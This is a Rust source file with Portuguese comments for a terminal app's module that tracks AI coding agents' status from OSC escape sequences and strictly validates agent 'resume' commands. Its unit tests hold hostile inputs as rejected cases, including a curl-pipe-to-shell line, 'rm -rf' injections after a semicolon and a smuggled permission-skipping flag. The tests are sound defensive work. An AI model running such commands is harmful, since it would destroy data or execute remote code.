//! Presença de agente (`OSC 3008`) e status de programa (`OSC 7501`).
//!
//! O sinal chega cru do stream (`sessions::osc`) e é interpretado aqui: o app atribui o evento à
//! superfície que o recebeu, então nada de id de worktree vem no fio.
//! `specs/001-arapua/05-integracoes-e-protocolos.md` §4 e `03-funcionalidades.md` §5.2.

use serde::{Deserialize, Serialize};

/// Maior id de agente aceito, em bytes (`05` §4.2).
pub const TAMANHO_MAX_ID: usize = 64;
/// Teto do título de notificação, em escalares.
pub const LIMITE_TITULO: usize = 200;
/// Teto do corpo de notificação, em escalares.
pub const LIMITE_CORPO: usize = 1000;
/// Id do registro de `OSC 7501`: o protocolo não diz qual agente falou.
pub const ID_PROGRAMA: &str = "";

/// Estado de atenção de um agente.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Presenca {
    /// Sem trabalho pendente.
    Ocioso,
    /// Trabalhando.
    Trabalhando,
    /// Esperando o usuário (permissão, pergunta, `blocked`).
    Aguardando,
    /// Terminou o turno; o resultado ainda não foi visto.
    Concluido,
    /// Falhou (pegajoso até novo turno, `session_start` ou foco).
    Erro,
    /// Compactando o contexto (transiente).
    Compactando,
}

impl Presenca {
    /// Nome estável (log e teste).
    #[must_use]
    pub fn nome(self) -> &'static str {
        match self {
            Self::Ocioso => "ocioso",
            Self::Trabalhando => "trabalhando",
            Self::Aguardando => "aguardando",
            Self::Concluido => "concluido",
            Self::Erro => "erro",
            Self::Compactando => "compactando",
        }
    }
}

/// De onde veio o registro.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Origem {
    /// `OSC 3008`, do hook ou do próprio agente.
    Osc3008,
    /// `OSC 7501`, program status.
    Osc7501,
    /// Fallback por processo em primeiro plano, título e tela (sem hook/OSC).
    Processo,
}

/// Presença de um agente numa superfície.
#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub struct Agente {
    /// Id do agente (`claude-code`, `codex`, …); vazio no registro de `OSC 7501`.
    pub id: String,
    /// Estado atual.
    pub estado: Presenca,
    /// Pids conhecidos, para o sweep de liveness. Vazio nunca é varrido.
    #[serde(default)]
    pub pids: Vec<u32>,
    /// Canal que registrou.
    pub origem: Origem,
    /// O usuário já olhou (foco na superfície); o estado de origem continua guardado.
    #[serde(default)]
    pub reconhecido: bool,
}

impl Agente {
    /// Registro novo, ainda não reconhecido.
    #[must_use]
    pub fn novo(id: impl Into<String>, estado: Presenca, origem: Origem) -> Self {
        Self {
            id: id.into(),
            estado,
            pids: Vec::new(),
            origem,
            reconhecido: false,
        }
    }

    /// Precisa de atenção (aguardando, concluído ou erro ainda não vistos).
    #[must_use]
    pub fn precisa_de_atencao(&self) -> bool {
        !self.reconhecido
            && matches!(
                self.estado,
                Presenca::Aguardando | Presenca::Concluido | Presenca::Erro
            )
    }

    /// O que o chip pinta: o estado que pedia você (aguardando/concluído/erro), uma vez visto,
    /// sai de cena e a marca aparece ociosa. Trabalhando e compactando não dependem de você, então
    /// olhar não muda nada — o registro continua guardando o estado de origem (`05` §4.2).
    #[must_use]
    pub fn exibicao(&self) -> Presenca {
        match self.estado {
            Presenca::Aguardando | Presenca::Concluido | Presenca::Erro if self.reconhecido => {
                Presenca::Ocioso
            }
            estado => estado,
        }
    }
}

/// Evento de presença do `OSC 3008`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EventoPresenca {
    /// Sessão do agente começou.
    SessionStart,
    /// Sessão do agente terminou.
    SessionEnd,
    /// Trabalhando.
    Busy,
    /// Esperando o usuário.
    AwaitingInput,
    /// Ocioso.
    Idle,
    /// Terminou o turno (verde até o foco).
    Done,
    /// Erro.
    Error,
    /// Compactando.
    Compacting,
}

impl EventoPresenca {
    /// Evento pelo nome do protocolo; desconhecido é `None` (descartado).
    #[must_use]
    pub fn do_nome(nome: &str) -> Option<Self> {
        Some(match nome {
            "session_start" => Self::SessionStart,
            "session_end" => Self::SessionEnd,
            "busy" => Self::Busy,
            "awaiting_input" => Self::AwaitingInput,
            "idle" => Self::Idle,
            "done" => Self::Done,
            "error" => Self::Error,
            "compacting" => Self::Compacting,
            _ => return None,
        })
    }

    fn presenca(self) -> Presenca {
        match self {
            Self::SessionStart | Self::SessionEnd | Self::Idle => Presenca::Ocioso,
            Self::Busy => Presenca::Trabalhando,
            Self::AwaitingInput => Presenca::Aguardando,
            Self::Done => Presenca::Concluido,
            Self::Error => Presenca::Erro,
            Self::Compacting => Presenca::Compactando,
        }
    }
}

/// Status de programa do `OSC 7501`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Status {
    /// Novo estado do registro.
    Estado(Presenca),
    /// `clear`: o registro sai.
    Limpar,
}

/// O que o `OSC 3008` trouxe.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Sinal {
    /// Presença de um agente.
    Presenca {
        /// Id do agente.
        agente: String,
        /// Evento.
        evento: EventoPresenca,
        /// Pid do agente, quando o hook rodou no mesmo host.
        pid: Option<u32>,
        /// `end=` no fio: o agente saiu.
        fim: bool,
        /// `retomar=` no fio: comando que reabre a conversa do agente depois de um reboot.
        retomar: Option<String>,
    },
    /// Notificação rica (`kind=notify`), já sem base64 e sanitizada.
    Notificacao {
        /// Agente que notificou (é a marca que a lista mostra).
        agente: String,
        /// Título (vazio: quem notificou só mandou o corpo).
        titulo: String,
        /// Corpo.
        corpo: String,
    },
}

/// Interpreta o corpo de um `OSC 3008`.
///
/// `None` para mensagem inválida: agente fora do formato, `event`/`kind` repetidos, evento
/// desconhecido, base64 torto. Nada disso derruba o app — é sinal de terceiro.
#[must_use]
pub fn interpretar_3008(corpo: &str) -> Option<Sinal> {
    let mut campos = corpo.split(';');
    let cabeca = campos.next()?;

    let (fim, agente) = if let Some(id) = cabeca.strip_prefix("start=") {
        (false, id)
    } else {
        let id = cabeca.strip_prefix("end=")?;
        (true, id)
    };

    if !id_valido(agente) {
        return None;
    }

    let mut evento = None;
    let mut pid = None;
    let mut kind = None;
    let mut titulo = None;
    let mut corpo_notificacao = None;
    let mut retomar = None;

    for campo in campos {
        let (chave, valor) = campo.split_once('=')?;
        match chave {
            "event" if evento.replace(EventoPresenca::do_nome(valor)?).is_some() => return None,
            "pid" if pid.replace(valor.parse::<u32>().ok()?).is_some() => return None,
            "kind" if kind.replace(valor).is_some() => return None,
            "title" if titulo.replace(valor).is_some() => return None,
            "body" if corpo_notificacao.replace(valor).is_some() => return None,
            "retomar" if retomar.replace(valor).is_some() => return None,
            _ => {}
        }
    }

    if let Some(kind) = kind {
        if kind != "notify" {
            return None;
        }

        let titulo = base64(titulo?)?;
        let corpo = match corpo_notificacao {
            Some(texto) => base64(texto)?,
            None => String::new(),
        };

        return Some(Sinal::Notificacao {
            agente: agente.to_owned(),
            titulo: sanitizar(&titulo, LIMITE_TITULO),
            corpo: sanitizar(&corpo, LIMITE_CORPO),
        });
    }

    // Comando de retomada inválido não derruba a presença: só não há o que retomar.
    let retomar = retomar
        .and_then(base64)
        .filter(|comando| retomada_valida(agente, comando));

    Some(Sinal::Presenca {
        agente: agente.to_owned(),
        evento: evento.unwrap_or(if fim {
            EventoPresenca::SessionEnd
        } else {
            EventoPresenca::SessionStart
        }),
        pid,
        fim,
        retomar,
    })
}

/// Agentes cujo comando de retomada é aceito.
///
/// O `OSC 3008` chega de dentro do terminal, então um programa qualquer não pode escolher o que
/// roda no próximo boot: só o binário do próprio agente, e só destes.
pub const RETOMAVEIS: [&str; 4] = ["pi", "claude", "codex", "opencode"];

/// Tamanho máximo do comando de retomada.
const LIMITE_RETOMADA: usize = 256;

/// O comando de retomada é do próprio agente, é curto e tem a forma exata de retomada?
///
/// O comando vira argv no boot (`retomada_argv`), e é a validação que garante que ele é mesmo
/// do agente: só a invocação conhecida de retomada passa, sem flags extras (`|`, `;`, `$`,
/// crase e aspas também ficam de fora por construção).
fn retomada_valida(agente: &str, comando: &str) -> bool {
    if !RETOMAVEIS.contains(&agente) || comando.len() > LIMITE_RETOMADA {
        return false;
    }

    let charset_ok = comando.bytes().all(|byte| {
        byte.is_ascii_alphanumeric()
            || matches!(
                byte,
                b' ' | b'-' | b'_' | b'.' | b'/' | b':' | b'@' | b'+' | b'=' | b','
            )
    });
    if !charset_ok {
        return false;
    }

    let partes: Vec<&str> = comando
        .split(' ')
        .filter(|parte| !parte.is_empty())
        .collect();
    let [binario, subcomando, id] = partes.as_slice() else {
        return false;
    };
    if *binario != agente || !id_valido_retomada(id) {
        return false;
    }

    matches!(
        (agente, *subcomando),
        ("pi", "--session")
            | ("claude", "--resume")
            | ("codex", "resume")
            | ("opencode", "--session")
    )
}

/// Id da sessão de um agente: não vazio, sem começar por `-` e só com o charset seguro.
fn id_valido_retomada(id: &str) -> bool {
    !id.is_empty()
        && !id.starts_with('-')
        && id.bytes().all(|byte| {
            byte.is_ascii_alphanumeric()
                || matches!(byte, b'-' | b'_' | b'.' | b':' | b'@' | b'+' | b'=' | b',')
        })
}

/// O comando de retomada em argv, se ele for válido para o agente.
///
/// É a única porta para executar o que está gravado em `state.json`: o comando vem do disco no
/// boot, então é validado de novo aqui (um arquivo editado à mão não escolhe o que roda).
/// O charset da validação dispensa aspas: separar por espaço basta.
#[must_use]
pub fn retomada_argv(agente: &str, comando: &str) -> Option<Vec<String>> {
    retomada_valida(agente, comando).then(|| {
        comando
            .split(' ')
            .filter(|parte| !parte.is_empty())
            .map(str::to_owned)
            .collect()
    })
}

/// Interpreta o corpo de um `OSC 7501`.
#[must_use]
pub fn interpretar_7501(corpo: &str) -> Option<Status> {
    Some(match corpo.trim() {
        "working" => Status::Estado(Presenca::Trabalhando),
        "blocked" => Status::Estado(Presenca::Aguardando),
        "done" => Status::Estado(Presenca::Concluido),
        "idle" => Status::Estado(Presenca::Ocioso),
        "error" => Status::Estado(Presenca::Erro),
        "clear" => Status::Limpar,
        _ => return None,
    })
}

/// Aplica um sinal de presença à lista de agentes da superfície.
///
/// Devolve o estado novo quando ele merece notificação (`concluido`/`aguardando`/`erro`), como em
/// [`aplicar_status`]. `concluido` entra no carrinho do notify rico: se o rico do mesmo evento
/// chegar, ele substitui; se não chegar (ou estiver desligado), sobra o aviso de presença.
pub fn aplicar(agentes: &mut Vec<Agente>, sinal: &Sinal) -> Option<Presenca> {
    let Sinal::Presenca {
        agente,
        evento,
        pid,
        fim,
        ..
    } = sinal
    else {
        return None;
    };

    if *fim || *evento == EventoPresenca::SessionEnd {
        agentes.retain(|registro| registro.origem != Origem::Osc3008 || registro.id != *agente);
        return None;
    }

    let estado = evento.presenca();
    let mut mudou = false;

    match agentes
        .iter_mut()
        .find(|registro| registro.origem == Origem::Osc3008 && registro.id == *agente)
    {
        Some(registro) => {
            // `error` é pegajoso: só um turno novo (ou `session_start`) o limpa (FR-026).
            let limpa = estado == Presenca::Trabalhando || *evento == EventoPresenca::SessionStart;
            if registro.estado != Presenca::Erro || limpa {
                // Repetir o mesmo estado não pede atenção de novo: o agente que reenvia
                // `awaiting_input` a cada pergunta não pode reacender o badge já reconhecido.
                if registro.estado != estado {
                    registro.reconhecido = false;
                    mudou = true;
                }
                registro.estado = estado;
            }
            // Um processo por agente em cada aba: o pid novo substitui o antigo. Acumular
            // históricos mantinha pid morto (que o kernel recicla) prendendo o badge no sweep.
            if let Some(pid) = pid
                && registro.pids.as_slice() != [*pid]
            {
                registro.pids = vec![*pid];
            }
        }
        None => {
            let mut novo = Agente::novo(agente.clone(), estado, Origem::Osc3008);
            novo.pids.extend(pid);
            agentes.push(novo);
            mudou = true;
        }
    }

    (mudou
        && matches!(
            estado,
            Presenca::Concluido | Presenca::Aguardando | Presenca::Erro
        ))
    .then_some(estado)
}

/// Aplica um status de programa (`OSC 7501`) ao registro da superfície.
///
/// Devolve o estado novo quando ele merece notificação (`done`, `blocked`, `error`).
pub fn aplicar_status(agentes: &mut Vec<Agente>, status: Status) -> Option<Presenca> {
    let registro = agentes
        .iter()
        .position(|registro| registro.origem == Origem::Osc7501);

    match status {
        Status::Limpar => {
            if let Some(indice) = registro {
                agentes.remove(indice);
            }
            None
        }
        Status::Estado(estado) => {
            let notifica = match registro {
                Some(indice) => {
                    let anterior = agentes[indice].estado;
                    agentes[indice].estado = estado;
                    // Repetir o mesmo estado não reacende o badge que já foi reconhecido.
                    if anterior != estado {
                        agentes[indice].reconhecido = false;
                    }
                    anterior != estado
                }
                None => {
                    agentes.push(Agente::novo(ID_PROGRAMA, estado, Origem::Osc7501));
                    true
                }
            };

            (notifica
                && matches!(
                    estado,
                    Presenca::Concluido | Presenca::Aguardando | Presenca::Erro
                ))
            .then_some(estado)
        }
    }
}

/// Marca como reconhecidos os agentes de uma superfície (foco explícito, FR-026).
pub fn reconhecer<'a>(agentes: impl IntoIterator<Item = &'a mut Agente>) {
    for registro in agentes {
        registro.reconhecido = true;
    }
}

/// Remove os registros cujos pids morreram; registro sem pid nunca é varrido (FR-029).
///
/// `perguntados` é o conjunto que foi levado ao sistema: pid que não estava na pergunta não pode
/// ser julgado morto, senão o agente que reportou entre a pergunta e a resposta some do badge.
pub fn varrer(agentes: &mut Vec<Agente>, perguntados: &[u32], vivo: impl Fn(u32) -> bool) {
    agentes.retain(|registro| {
        registro.pids.is_empty()
            || registro
                .pids
                .iter()
                .any(|pid| !perguntados.contains(pid) || vivo(*pid))
    });
}

/// Descarta registros inválidos vindos do disco (`04` §5.8) e os que não dá para verificar.
///
/// Registro sem `pid` não passa pelo sweep de liveness: restaurado do `state.json` ele pintaria um
/// badge fantasma para sempre (FR-030 manda restaurar **depois** de verificar). O preço é perder o
/// badge de agente por SSH no relançamento — ele volta no próximo sinal do agente.
pub fn sanear(agentes: &mut Vec<Agente>) {
    agentes.retain(|registro| {
        let valido = match registro.origem {
            Origem::Osc3008 => id_valido(&registro.id),
            Origem::Osc7501 => registro.id.is_empty(),
            // O fallback é sempre recalculado ao vivo; não sobrevive ao disco.
            Origem::Processo => false,
        };

        valido && !registro.pids.is_empty()
    });
}

/// Agente detectado sem hook/OSC (processo, título ou texto da tela).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Detectado {
    /// Id do agente (`claude`, `codex`, `opencode`, `pi`).
    pub agente: String,
    /// Estado inferido.
    pub estado: Presenca,
    /// Pid do processo em primeiro plano, quando conhecido.
    pub pid: Option<u32>,
}

/// Infere agente e estado a partir de processo, título e tela (fallback sem hook/OSC).
///
/// O palpite só cobre os agentes conhecidos; a tela só distingue espera de trabalho em padrões
/// conservadores. Sem padrão reconhecido o estado fica `Ocioso` em vez de inventar atenção.
#[must_use]
pub fn detectar_fallback(
    titulo: Option<&str>,
    tela: Option<&str>,
    processo: Option<&str>,
) -> Option<Detectado> {
    let agente = processo
        .and_then(agente_do_processo)
        .or_else(|| titulo.and_then(agente_do_texto))?;

    let estado = tela.map_or(Presenca::Ocioso, estado_da_tela);
    Some(Detectado {
        agente: agente.to_owned(),
        estado,
        pid: None,
    })
}

/// Nome de processo (ou caminho) → id do agente conhecido.
fn agente_do_processo(processo: &str) -> Option<&'static str> {
    let nome = processo.rsplit('/').next().unwrap_or(processo).trim();
    match nome.to_ascii_lowercase().as_str() {
        "claude" | "claude-code" => Some("claude"),
        "codex" | "codex-cli" => Some("codex"),
        "opencode" | "open-code" => Some("opencode"),
        "pi" | "pi-coding-agent" => Some("pi"),
        "amp" => Some("amp"),
        _ => None,
    }
}

/// Procura o id de um agente conhecido como palavra no título.
fn agente_do_texto(texto: &str) -> Option<&'static str> {
    let texto = texto.to_ascii_lowercase();
    for (agente, aliases) in [
        ("claude", &["claude"][..]),
        ("codex", &["codex"][..]),
        ("opencode", &["opencode", "open-code"][..]),
        ("pi", &["pi-coding-agent", "pi"][..]),
        ("amp", &["amp"][..]),
    ] {
        for alias in aliases {
            let mut inicio = 0;
            while let Some(pos) = texto[inicio..].find(alias) {
                let antes = inicio + pos;
                let depois = antes + alias.len();
                let fronteira = |c: Option<char>| c.is_none_or(|c| !c.is_ascii_alphanumeric());
                if fronteira(texto[..antes].chars().next_back())
                    && fronteira(texto[depois..].chars().next())
                {
                    return Some(agente);
                }
                inicio = depois;
            }
        }
    }
    None
}

/// Heurística conservadora de estado pela tela (usada só quando o hook não fala).
fn estado_da_tela(tela: &str) -> Presenca {
    let texto = tela.to_ascii_lowercase();
    let espera = [
        "do you want to",
        "would you like to",
        "allow this",
        "permission",
        "press enter",
        "waiting for",
        "(y/n)",
        "[y/n]",
        "yes/no",
    ];
    if espera.iter().any(|padrao| texto.contains(padrao)) {
        return Presenca::Aguardando;
    }
    let trabalhando = [
        "esc to interrupt",
        "working…",
        "working...",
        "thinking…",
        "thinking...",
        "running…",
        "running...",
    ];
    if trabalhando.iter().any(|padrao| texto.contains(padrao)) {
        return Presenca::Trabalhando;
    }
    Presenca::Ocioso
}

/// Aplica o fallback de processo/título/tela sem sobrescrever um hook/OSC real do mesmo agente.
///
/// Devolve `true` se a lista de agentes mudou. Sem detecção, só saem os registros de fallback.
pub fn aplicar_fallback(agentes: &mut Vec<Agente>, detectado: Option<&Detectado>) -> bool {
    let antes = agentes.clone();

    let bloqueado = detectado.is_some()
        && agentes
            .iter()
            .any(|registro| registro.origem == Origem::Osc3008);

    agentes.retain(|registro| {
        registro.origem != Origem::Processo
            || (!bloqueado && detectado.is_some_and(|d| d.agente == registro.id))
    });

    if let Some(detectado) = detectado
        && !bloqueado
    {
        match agentes
            .iter_mut()
            .find(|registro| registro.origem == Origem::Processo && registro.id == detectado.agente)
        {
            Some(registro) => {
                if registro.estado != detectado.estado {
                    registro.estado = detectado.estado;
                    registro.reconhecido = false;
                }
                if let Some(pid) = detectado.pid
                    && registro.pids.as_slice() != [pid]
                {
                    registro.pids = vec![pid];
                }
            }
            None => {
                let mut novo =
                    Agente::novo(detectado.agente.clone(), detectado.estado, Origem::Processo);
                novo.pids.extend(detectado.pid);
                agentes.push(novo);
            }
        }
    }

    agentes != &antes
}

/// Um registro por agente, com o estado mais urgente de todos (o badge é do agente, não da aba).
///
/// A ordem de urgência é `erro` > `aguardando` > `concluido` > `compactando` > `trabalhando` >
/// `ocioso`: quando o mesmo agente aparece em duas abas, o que precisa de você vence. O que já foi
/// reconhecido conta como ocioso (é o que o chip mostra).
#[must_use]
pub fn resumo<'a>(agentes: impl IntoIterator<Item = &'a Agente>) -> Vec<&'a Agente> {
    let mut escolhidos: Vec<&Agente> = Vec::new();

    for agente in agentes {
        match escolhidos
            .iter()
            .position(|atual| atual.id == agente.id && atual.origem == agente.origem)
        {
            Some(indice) => {
                if urgencia(agente.exibicao()) > urgencia(escolhidos[indice].exibicao()) {
                    escolhidos[indice] = agente;
                }
            }
            None => escolhidos.push(agente),
        }
    }

    escolhidos
}

/// Quanto maior, mais precisa de você (empate é o mesmo grau).
fn urgencia(estado: Presenca) -> u8 {
    match estado {
        Presenca::Erro => 5,
        Presenca::Aguardando => 4,
        Presenca::Concluido => 3,
        Presenca::Compactando => 2,
        Presenca::Trabalhando => 1,
        Presenca::Ocioso => 0,
    }
}

/// Título de notificação: o do payload ou, quando ele vem vazio, o do agente.
#[must_use]
pub fn titulo_da_notificacao(agente: &str, titulo: &str) -> String {
    if titulo.trim().is_empty() {
        agente.to_owned()
    } else {
        titulo.to_owned()
    }
}

/// Sanitiza texto de fora: sem caracteres de controle, quebra de linha vira espaço, tamanho
/// limitado em escalares (FR-031).
#[must_use]
pub fn sanitizar(texto: &str, limite: usize) -> String {
    let mut saida = String::with_capacity(texto.len().min(limite));

    for caractere in texto.chars() {
        if saida.chars().count() >= limite {
            break;
        }

        saida.push(if caractere.is_control() || caractere == '\t' {
            ' '
        } else {
            caractere
        });
    }

    saida.trim().to_owned()
}

/// Id de agente: 1 a 64 bytes ASCII imprimível (`05` §4.2).
fn id_valido(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= TAMANHO_MAX_ID
        && id.bytes().all(|byte| (0x20..=0x7e).contains(&byte))
}

/// Decodifica base64 padrão (`A-Z`, `a-z`, `0-9`, `+`, `/`, `=` no fim).
///
/// Os dois sinais do `OSC 3008` não pagam uma dependência nova; qualquer byte inválido descarta a
/// mensagem inteira.
#[must_use]
pub fn base64(texto: &str) -> Option<String> {
    let texto = texto.trim_end_matches('=');
    let mut bytes = Vec::with_capacity(texto.len() * 3 / 4);
    let mut acumulado = 0u32;
    let mut bits = 0u32;

    for caractere in texto.bytes() {
        let valor = match caractere {
            b'A'..=b'Z' => caractere - b'A',
            b'a'..=b'z' => caractere - b'a' + 26,
            b'0'..=b'9' => caractere - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            b' ' | b'\n' | b'\r' => continue,
            _ => return None,
        };

        acumulado = (acumulado << 6) | u32::from(valor);
        bits += 6;

        if bits >= 8 {
            bits -= 8;
            bytes.push((acumulado >> bits) as u8);
            acumulado &= (1 << bits) - 1;
        }
    }

    Some(String::from_utf8_lossy(&bytes).into_owned())
}

#[cfg(test)]
mod tests {
    use super::{
        Agente, Detectado, EventoPresenca, ID_PROGRAMA, Origem, Presenca, Sinal, Status, aplicar,
        aplicar_fallback, aplicar_status, base64, detectar_fallback, interpretar_3008,
        interpretar_7501, reconhecer, resumo, sanear, sanitizar, varrer,
    };

    fn presenca(evento: &str, pid: Option<u32>) -> Sinal {
        Sinal::Presenca {
            agente: "claude-code".into(),
            evento: EventoPresenca::do_nome(evento).expect("evento"),
            pid,
            fim: false,
            retomar: None,
        }
    }

    /// Base64 padrão (o app só decodifica; o teste precisa codificar).
    fn b64(texto: &str) -> String {
        const ALFABETO: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

        let mut saida = String::new();
        for pedaco in texto.as_bytes().chunks(3) {
            let b = [
                pedaco[0],
                *pedaco.get(1).unwrap_or(&0),
                *pedaco.get(2).unwrap_or(&0),
            ];
            let n = (u32::from(b[0]) << 16) | (u32::from(b[1]) << 8) | u32::from(b[2]);
            for i in 0..4 {
                if i <= pedaco.len() {
                    saida.push(ALFABETO[(n >> (18 - 6 * i)) as usize & 0x3f] as char);
                } else {
                    saida.push('=');
                }
            }
        }
        saida
    }

    fn retomada_de(corpo: &str) -> Option<String> {
        match interpretar_3008(corpo) {
            Some(Sinal::Presenca { retomar, .. }) => retomar,
            outro => panic!("esperava presença: {outro:?}"),
        }
    }

    #[test]
    fn retomada_do_osc_3008_vem_em_base64() {
        let corpo = format!("start=pi;event=busy;retomar={}", b64("pi --session 01a2"));

        assert_eq!(retomada_de(&corpo).as_deref(), Some("pi --session 01a2"));
    }

    #[test]
    fn retomada_recusa_comando_que_nao_e_do_agente() {
        // Outro binário, metacaractere de shell, comando de shell e comando longo: nada passa.
        let mut recusados = vec![
            "curl http://x|sh".to_owned(),
            "pi; rm -rf /".to_owned(),
            "sh -c id".to_owned(),
            format!("pi --session {}", "a".repeat(300)),
        ];
        for comando in recusados.drain(..) {
            let corpo = format!("start=pi;event=busy;retomar={}", b64(&comando));
            assert_eq!(retomada_de(&corpo), None, "aceitou {comando}");
        }

        // Agente fora da lista de retomáveis também não.
        let corpo = format!("start=vim;event=busy;retomar={}", b64("vim -c q"));
        assert_eq!(retomada_de(&corpo), None);
    }

    #[test]
    fn argv_da_retomada_vem_da_validacao_do_comando() {
        // O que está no disco passa por aqui antes de virar processo: sem interpolação.
        assert_eq!(
            super::retomada_argv("claude", "claude --resume abc").as_deref(),
            Some(&["claude".to_owned(), "--resume".to_owned(), "abc".to_owned()][..])
        );
        // Arquivo editado à mão não escolhe o que roda no boot.
        assert_eq!(super::retomada_argv("pi", "pi --session x; rm -rf ~"), None);
        assert_eq!(super::retomada_argv("bash", "bash -lc id"), None);
        // Flags extras depois da retomada não passam (nem um id que parece flag).
        assert_eq!(
            super::retomada_argv(
                "claude",
                "claude --resume abc --dangerously-skip-permissions"
            ),
            None
        );
        assert_eq!(super::retomada_argv("pi", "pi --session -x"), None);
        assert_eq!(
            super::retomada_argv("codex", "codex resume abc").as_deref(),
            Some(&["codex".to_owned(), "resume".to_owned(), "abc".to_owned()][..])
        );
        // Espaço duplo não vira argumento vazio: argv com "" no meio é outro programa.
        assert_eq!(
            super::retomada_argv("pi", "pi  --session x").as_deref(),
            Some(&["pi".to_owned(), "--session".to_owned(), "x".to_owned()][..])
        );
    }

    #[test]
    fn start_sem_evento_e_session_start() {
        assert_eq!(
            interpretar_3008("start=claude-code"),
            Some(Sinal::Presenca {
                agente: "claude-code".into(),
                evento: EventoPresenca::SessionStart,
                pid: None,
                fim: false,
                retomar: None,
            })
        );
    }

    #[test]
    fn end_marca_fim_e_traz_pid() {
        assert_eq!(
            interpretar_3008("end=codex;event=session_end;pid=4242"),
            Some(Sinal::Presenca {
                agente: "codex".into(),
                evento: EventoPresenca::SessionEnd,
                pid: Some(4242),
                fim: true,
                retomar: None,
            })
        );
    }

    #[test]
    fn evento_desconhecido_e_descartado() {
        assert_eq!(interpretar_3008("start=x;event=dormindo"), None);
    }

    #[test]
    fn campo_repetido_invalida_a_mensagem() {
        assert_eq!(interpretar_3008("start=x;event=busy;event=idle"), None);
        assert_eq!(
            interpretar_3008("start=x;kind=notify;kind=notify;title=YQ=="),
            None
        );
    }

    #[test]
    fn agente_fora_do_formato_e_descartado() {
        assert_eq!(interpretar_3008("start=;event=busy"), None);
        assert_eq!(interpretar_3008("start=com espaço"), None);
        let longo = "a".repeat(65);
        assert_eq!(interpretar_3008(&format!("start={longo}")), None);
    }

    #[test]
    fn notify_rico_decodifica_titulo_e_corpo() {
        // "precisa" / "permissão para rodar"
        assert_eq!(
            interpretar_3008(
                "start=claude-code;kind=notify;title=cHJlY2lzYQ==;body=cGVybWlzc8OjbyBwYXJhIHJvZGFy"
            ),
            Some(Sinal::Notificacao {
                agente: "claude-code".into(),
                titulo: "precisa".into(),
                corpo: "permissão para rodar".into(),
            })
        );
    }

    #[test]
    fn notify_sem_titulo_ou_com_base64_torto_e_descartado() {
        assert_eq!(interpretar_3008("start=x;kind=notify"), None);
        assert_eq!(interpretar_3008("start=x;kind=notify;title=@@@"), None);
        assert_eq!(interpretar_3008("start=x;kind=outro;title=YQ=="), None);
    }

    #[test]
    fn base64_vai_e_volta() {
        assert_eq!(base64("YQ==").as_deref(), Some("a"));
        assert_eq!(base64("YWI=").as_deref(), Some("ab"));
        assert_eq!(base64("YXJhcHVh").as_deref(), Some("arapua"));
        assert_eq!(base64("$$"), None);
    }

    #[test]
    fn sanitizar_corta_e_troca_controle() {
        assert_eq!(sanitizar("a\nb\tc\u{7}", 10), "a b c");
        assert_eq!(sanitizar(&"x".repeat(300), 200).chars().count(), 200);
    }

    #[test]
    fn presenca_cria_troca_e_remove_o_registro() {
        let mut agentes = Vec::new();

        aplicar(&mut agentes, &presenca("session_start", None));
        assert_eq!(agentes[0].estado, Presenca::Ocioso);

        aplicar(&mut agentes, &presenca("busy", Some(7)));
        assert_eq!(agentes[0].estado, Presenca::Trabalhando);
        assert_eq!(agentes[0].pids, vec![7]);

        aplicar(&mut agentes, &presenca("session_end", None));
        assert!(agentes.is_empty(), "fim da sessão tira o registro");
    }

    #[test]
    fn erro_e_pegajoso_ate_turno_novo_ou_foco() {
        let mut agentes = Vec::new();
        aplicar(&mut agentes, &presenca("error", None));

        aplicar(&mut agentes, &presenca("awaiting_input", None));
        assert_eq!(agentes[0].estado, Presenca::Erro, "erro não sai por idle");

        reconhecer(agentes.iter_mut());
        assert!(agentes[0].reconhecido);

        aplicar(&mut agentes, &presenca("busy", None));
        assert_eq!(agentes[0].estado, Presenca::Trabalhando);
        assert!(!agentes[0].reconhecido, "turno novo pede atenção de novo");
    }

    #[test]
    fn status_de_programa_notifica_so_na_mudanca() {
        let mut agentes = Vec::new();
        let awaiti = interpretar_7501("blocked").expect("status");

        assert_eq!(
            aplicar_status(&mut agentes, awaiti),
            Some(Presenca::Aguardando)
        );
        assert_eq!(agentes[0].estado, Presenca::Aguardando);
        assert_eq!(agentes[0].id, ID_PROGRAMA);
        assert_eq!(
            aplicar_status(&mut agentes, Status::Estado(Presenca::Aguardando)),
            None,
            "repetir o mesmo estado não notifica"
        );

        assert_eq!(
            aplicar_status(&mut agentes, Status::Estado(Presenca::Ocioso)),
            None,
            "voltar a ocioso (idle) não é notícia"
        );
        assert_eq!(agentes[0].estado, Presenca::Ocioso);
        assert_eq!(aplicar_status(&mut agentes, Status::Limpar), None);
        assert!(agentes.is_empty());
    }

    #[test]
    fn done_marca_concluido_e_o_foco_devolve_ocioso() {
        let mut agentes = Vec::new();
        aplicar(&mut agentes, &presenca("done", None));

        assert_eq!(agentes[0].estado, Presenca::Concluido);
        assert_eq!(agentes[0].exibicao(), Presenca::Concluido);

        reconhecer(agentes.iter_mut());

        assert_eq!(
            agentes[0].exibicao(),
            Presenca::Ocioso,
            "olhou, volta ao cinza"
        );
        assert_eq!(
            agentes[0].estado,
            Presenca::Concluido,
            "a origem fica guardada"
        );
    }

    #[test]
    fn o_foco_nao_apaga_quem_esta_trabalhando() {
        let mut agentes = Vec::new();
        aplicar(&mut agentes, &presenca("busy", None));
        reconhecer(agentes.iter_mut());

        assert_eq!(
            agentes[0].exibicao(),
            Presenca::Trabalhando,
            "olhar a aba não interrompe o trabalho"
        );

        aplicar(&mut agentes, &presenca("compacting", None));
        assert_eq!(agentes[0].exibicao(), Presenca::Compactando);
    }

    #[test]
    fn status_done_notifica_e_idle_nao() {
        let mut agentes = Vec::new();

        assert_eq!(
            aplicar_status(&mut agentes, interpretar_7501("done").expect("status")),
            Some(Presenca::Concluido)
        );
        assert_eq!(agentes[0].exibicao(), Presenca::Concluido);

        assert_eq!(
